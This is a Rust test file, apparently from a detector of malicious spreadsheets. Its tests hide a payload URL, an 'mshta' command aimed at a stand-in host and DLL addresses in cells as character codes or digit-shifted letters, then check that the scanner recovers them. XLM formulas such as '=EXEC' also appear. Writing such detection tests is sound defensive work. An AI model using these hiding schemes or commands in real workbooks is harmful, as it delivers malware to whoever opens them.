        let address = "http://198.51.100.7/files/a.exe";
        let rows: Vec<(String, String)> = address
            .bytes()
            .enumerate()
            .map(|(row, code)| (format!("C{}", row + 2), code.to_string()))
            .chain([
                ("C1".to_string(), "20000".to_string()),
                ("A1".to_string(), "7".to_string()),
            ])
            .collect();
        let cells: Vec<(&str, &str)> = rows
            .iter()
            .map(|(at, code)| (at.as_str(), code.as_str()))
            .collect();
        let features = examined(book(&[("Sheet1", false, &cells)]));
        assert_eq!(
            evidence(&features, "cell_packed_text"),
            [format!("Sheet1: numbers in cells: {address}")]
        );
        assert_eq!(
            evidence(&features, "hidden_url"),
            [format!("numbers in cells: {address}")]
        );

        // Each number says where the character of its row belongs
        let command = "mshta http://a.test/b";
        let mut book = Book::default();
        let page = book.sheet("Sheet2", "", false, false);
        for (at, code) in command.bytes().enumerate() {
            book.value(
                (page, code as u32 - 1, at as u32),
                Value::Number(at as f64 + 1.0),
            );
        }
        assert_eq!(
            evidence(&examined(book), "cell_packed_text"),
            [format!("Sheet2: the rows of numbered cells: {command}")]
        );

        // Letters that are shifted by the digits of another cell
        let hosts = "example.test/files/a.dllE,other.example/b.dll";
        let digits: String = (0..hosts.len() + 3)
            .map(|at| char::from(b'0' + (at * 7 % 10) as u8))
            .collect();
        let shifted: String = hosts
            .bytes()
            .zip(digits.bytes())
            .map(|(letter, digit)| (letter - (digit - b'0')) as char)
            .collect();
        let features = examined(book_of_texts(&[
            &digits,
            &shifted,
            "a text that says nothing at all",
        ]));
        assert_eq!(
            evidence(&features, "cell_packed_text"),
            [format!("Sheet1: letters shifted by digits: {hosts}")]
        );
    }

    fn book_of_texts(texts: &[&str]) -> Book {
        let mut book = Book::default();
        let page = book.sheet("Sheet1", "", false, false);
        for (row, text) in texts.iter().enumerate() {
            book.value((page, row as u32, 0), Value::Text(text.to_string()));
        }
        book
    }

    #[test]
    fn ordinary_sheets_and_endless_formulas_do_no_harm() {
        // Numbers that are no text, and text that is not shifted
        let rows: Vec<(String, String)> = (0..300)
            .map(|row| (format!("A{}", row + 1), (32 + row * 7 % 95).to_string()))
            .collect();
        let cells: Vec<(&str, &str)> = rows
            .iter()
            .map(|(at, code)| (at.as_str(), code.as_str()))
            .collect();
        let features = examined(book(&[("Sheet1", false, &cells)]));
        assert!(features.indicators.is_empty());
        let features = examined(book_of_texts(&[
            "12345678901234567890",
            "an ordinary line of text",
        ]));
        assert!(features.indicators.is_empty());

        // Cells that name each other, a cell that doubles another many times over, and a
        // formula that writes itself anew on every pass
        let mut cells: Vec<(String, String)> = (1..40)
            .map(|row| (format!("B{row}"), format!("=B{}&B{}", row + 1, row + 1)))
            .collect();
        cells.push(("B40".into(), "=REPT(\"ab\",40)".into()));
        cells.push(("A1".into(), "=A2&\"x\"".into()));
        cells.push(("A2".into(), "=A1&\"y\"".into()));
        cells.push((
            "A3".into(),
            "=FORMULA(\"=FORMULA(\"\"x\"\"&R3C3,R3C3)\",R4C1)".into(),
        ));
        cells.push(("C3".into(), "x".into()));
        cells.push(("A5".into(), "=EXEC(B1)".into()));
        let cells: Vec<(&str, &str)> = cells
            .iter()
            .map(|(at, formula)| (at.as_str(), formula.as_str()))
            .collect();
        let features = examined(book(&[("Macro1", true, &cells)]));
        assert!(features.has("xlm_worked_out"));
        assert!(evidence(&features, "xlm_worked_out")
            .iter()
            .all(|line| line.len() <= 220));
    }
}
